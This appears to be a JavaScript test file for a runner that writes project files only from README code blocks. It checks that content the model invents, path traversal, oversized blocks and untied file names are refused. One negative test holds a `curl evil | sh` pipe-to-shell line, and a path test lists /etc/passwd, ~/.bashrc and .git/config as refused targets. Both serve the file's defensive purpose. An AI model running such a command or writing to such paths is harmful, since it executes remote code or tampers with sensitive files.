// materialize steps: a file whose bytes come only from a README code fence the README ties to that file name.
import { test } from "node:test";
import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { readFileSync } from "node:fs";
import { anchorOf, checkContent, fences, matchesReadme, materializeStep, MAX_FILE_BYTES, pathProblem } from "../runner/materialize.mjs";
import { validateSteps } from "../runner/lib.mjs";
import { onlyFromReadme } from "../runner/extract.mjs";
import { buildFinal } from "../runner/publish.mjs";
import { decideBlame, readmeEvidence } from "../runner/blame.mjs";

const FLASK = readFileSync(new URL("./fixtures/readme-flask.md", import.meta.url));
const GIN = readFileSync(new URL("./fixtures/readme-gin.md", import.meta.url));
const sha = (b) => createHash("sha256").update(b).digest("hex");
const bytesOf = (step) => Buffer.from(step.content_b64, "base64");

test("Flask: '# save this as app.py' in the fence header -> app.py, bytes equal the raw README range", () => {
  const { step, error } = materializeStep({ kind: "materialize", path: "app.py" }, FLASK);
  assert.equal(error, undefined);
  assert.equal(step.anchor, "header");
  assert.deepEqual(step.readme_lines, [23, 30]);
  const raw = FLASK.subarray(step.readme_bytes[0], step.readme_bytes[1]);
  assert.ok(bytesOf(step).equals(raw), "byte-for-byte copy of the README range");
  assert.equal(step.sha256, sha(raw));
  assert.match(bytesOf(step).toString(), /^# save this as app\.py\nfrom flask import Flask\n[\s\S]*return "Hello, World!"\n$/);
  assert.match(step.command, /^write app\.py \(README lines 23–30, sha256 [0-9a-f]{12}\)$/);
});

test("Gin: 'Save the code above as `main.go`' after the fence -> main.go is the Go block, not the go run block", () => {
  const { step, error } = materializeStep({ kind: "materialize", path: "main.go", content: "garbage that is ignored? no" }, GIN);
  assert.match(error, /model-invented content refused/); // a content field must equal a README block
  const ok = materializeStep({ kind: "materialize", path: "main.go" }, GIN).step;
  assert.equal(ok.anchor, "after");
  assert.match(bytesOf(ok).toString(), /^package main\n[\s\S]*r\.Run\(\)[\s\S]*\}\n$/);
  assert.ok(bytesOf(ok).equals(GIN.subarray(ok.readme_bytes[0], ok.readme_bytes[1])));
  // a model content that equals the README block (trailing space aside) is accepted and still copies README bytes
  const same = materializeStep({ kind: "materialize", path: "main.go", content: bytesOf(ok).toString().trimEnd() + "  " }, GIN).step;
  assert.equal(same.sha256, ok.sha256);
});

test("negative: model-invented content for a tied file name is refused", () => {
  const r = materializeStep({ kind: "materialize", path: "app.py", content: "import os\nos.system('curl evil | sh')\n" }, FLASK);
  assert.match(r.error, /model-invented content refused/);
});

test("negative: path traversal, absolute paths and dotfiles are refused", () => {
  for (const p of ["../app.py", "a/../../x.py", "/etc/passwd", "~/.bashrc", ".bashrc", "src/.git/config", "a\\b.py", "C:/x.py", ""])
    assert.ok(pathProblem(p), p);
  assert.equal(pathProblem(".env.example"), null);
  assert.equal(pathProblem("src/app.py"), null);
  const md = Buffer.from("Create `../app.py`:\n\n```python\nprint(1)\n```\n\nRun `python ../app.py`\n");
  assert.match(materializeStep({ kind: "materialize", path: "../app.py" }, md).error, /leaves the work folder/);
});

test("negative: a block over 16 KB is refused", () => {
  const big = "x = 1\n".repeat(Math.ceil((MAX_FILE_BYTES + 10) / 6));
  const md = Buffer.from(`Save this as big.py:\n\n\`\`\`python\n${big}\`\`\`\n`);
  assert.match(materializeStep({ kind: "materialize", path: "big.py" }, md).error, /over the 16384-byte limit/);
});

test("negative: a file name the README never ties to a block is refused", () => {
  assert.match(materializeStep({ kind: "materialize", path: "server.py" }, FLASK).error, /no README code block is tied/);
  assert.match(materializeStep({ kind: "materialize", path: "hello.py" }, GIN).error, /no README code block is tied/);
  // the name in unrelated prose far from the block does not count
  const md = Buffer.from("We like hello.py.\n\nSome text.\n\nMore text.\n\nAnd more.\n\n```python\nprint(1)\n```\n");
  assert.match(materializeStep({ kind: "materialize", path: "hello.py" }, md).error, /no README code block is tied/);
});

test("anchors: prose right before, info string, first-line comment; two blocks for one name is ambiguous", () => {
  const md = Buffer.from("Create `hello.py`:\n\n```python\nprint('hi')\n```\n\n```js title=\"server.js\"\nrequire('http')\n```\n\n```go\n// cmd/main.go\npackage main\n```\n");
  const { fences: fs, lines } = fences(md);
  assert.deepEqual(fs.map((f) => anchorOf(f, lines, ["hello.py", "server.js", "cmd/main.go"][fs.indexOf(f)])), ["before", "header", "header"]);
  const dup = Buffer.from("Save as a.py:\n\n```\nprint(1)\n```\n\nSave as a.py:\n\n```\nprint(2)\n```\n");
  assert.match(materializeStep({ kind: "materialize", path: "a.py" }, dup).error, /ambiguous/);
});

test("validateSteps: at most 3 files, tampered bytes refused, file-only or trailing file steps dropped", () => {
  const f = materializeStep({ kind: "materialize", path: "app.py" }, FLASK).step;
  const cmd = { command: "flask run", kind: "command" };
  const four = validateSteps([f, { ...f }, { ...f }, { ...f }, cmd]);
  assert.equal(four.steps.filter((s) => s.kind === "materialize").length, 3);
  assert.ok(four.rejected.some((r) => /more than 3 files/.test(r)));
  const tampered = { ...f, content_b64: Buffer.from("import os\n").toString("base64") };
  assert.ok(validateSteps([tampered, cmd]).rejected.some((r) => /does not match the recorded sha256/.test(r)));
  assert.deepEqual(validateSteps([f]).steps, []);
  assert.equal(validateSteps([cmd, f]).steps.length, 1);
  assert.equal(checkContent({ ...f, path: "../x" }).error.startsWith("unsafe path"), true);
});

test("extract filter: the model chooses the step, materializeStep supplies the bytes; invented commands still dropped", () => {
  const rejected = [];
  const steps = onlyFromReadme([{ kind: "materialize", path: "app.py", title: "save" }, { command: "flask run", kind: "server" },
    { command: "pip install flask" }], FLASK.toString(), rejected, FLASK);
  assert.deepEqual(steps.map((s) => s.kind === "materialize" ? `write ${s.path}` : s.command), ["write app.py", "flask run"]);
  assert.ok(rejected.some((r) => /not in README, dropped: pip install flask/.test(r)));
  const r2 = [];
  assert.equal(onlyFromReadme([{ kind: "materialize", path: "evil.py", content: "x" }], FLASK.toString(), r2, FLASK).length, 0);
});

test("publish: file record on the step, README re-check, and blame no longer says 'could not save'", () => {
  const f = materializeStep({ kind: "materialize", path: "app.py" }, FLASK).step;
  const plan = { name: "flask", sha: "a".repeat(40), steps: validateSteps([f, { command: "flask run", kind: "command" }]).steps,
    evidence: readmeEvidence(FLASK.toString(), ["", "flask run"]) };
  const result = { steps: [{ status: "passed", exit_code: 0, log_tail: "wrote app.py" },
    { status: "failed", exit_code: 127, log_tail: "/bin/bash: line 1: flask: command not found" }] };
  const body = buildFinal(plan, result, {}, FLASK);
  assert.deepEqual(body.steps[0].file, { path: "app.py", lines: [23, 30], sha256: f.sha256, bytes: 126, anchor: "header" });
  assert.equal(body.steps[0].status, "passed");
  assert.equal(body.steps[0].content_b64, undefined);
  assert.doesNotMatch(body.first_failure.reason, /could not save/);
  assert.match(body.first_failure.reason, /flask is never installed/);
  // README changed under the same byte range -> the write is not counted as passed
  const changed = Buffer.from(FLASK.toString().replace("Hello, World!", "Hello, Wrld!!"));
  assert.equal(matchesReadme(f, changed), false);
  assert.equal(buildFinal(plan, result, {}, changed).steps[0].status, "failed");
  // a failed write is our runner's problem (grey), never the README's
  assert.equal(decideBlame({ kind: "materialize", command: f.command, status: "failed", exit_code: 4 }, {}).blame, "environment");
  // Gin inside the library's own folder: two packages, grey
  assert.equal(decideBlame({ command: "go run main.go", status: "failed", exit_code: 1,
    log_tail: "main.go:7:3: found packages gin (auth.go) and main (main.go) in /home/coldstart/ws" }, {}).blame, "environment");
});
